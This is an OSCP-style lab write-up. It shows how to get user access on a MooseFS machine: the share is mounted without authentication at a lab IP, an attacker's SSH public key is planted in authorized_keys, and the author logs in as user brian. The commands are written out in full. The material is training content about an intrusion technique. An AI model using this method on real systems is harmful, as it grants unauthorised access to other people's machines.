# 107 moosefs 20 user

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/107-moosefs_20_user.pdf`
> Category: `misc`

## Page 1

I ask for a lot people in raids, and all them say: no one on market have phplist, moosefs & PE on
         tomcat 8.5.47 (even just RCE - users). But here we are:

                                                 Moosefs

    1. You can’t RCE this machine just by recon/search for public exploiting resources.
    2. The root cause is no flaw. You need to read this one and following the instruction.



https://moosefs.com/blog/how-install-moosefs/



In clients section:




You cant mount it, write ssh key on it and ssh to the machine.

## Page 2

More detail:

   1. Install moosefs-client
   2. Mkdir mount (folder)
   3. Following the instruction and mount
          a. mfsmount /mount/folder -H 192.168.25.107
   4. ls -la
         total 19
         drwxrwxrwx 3 root       root 12900 Feb 21 09:30 .
         drwxr-xr-x 6 root       root 4096 Jul 28 17:56 ..
         -rw------- 1 user_local 1000    70 Jan 24 2020 .bash_history
         -rw-r--r-- 1 user_local 1000     0 Jan 24 2020 .bash_profile
         -rw-r--r-- 1 user_local 1000     0 Jan 24 2020 .bashrc
         drwxr-xr-x 2 user_local 1000     1 Jan 24 2020 .ssh
         -rw-r--r-- 1 user_local 1000    59 Jul 28 17:57 .sync
   5. Create ssh keygen, move it into .ssh folder
          a. cp id_rsa.pub /mount/folder/.ssh/authorized_keys
   6. On .sync file, you can see user is brian




   7. Then you can ssh with brian shell and got the local.txt
             ssh -i id_rsa brian@192.168.25.107
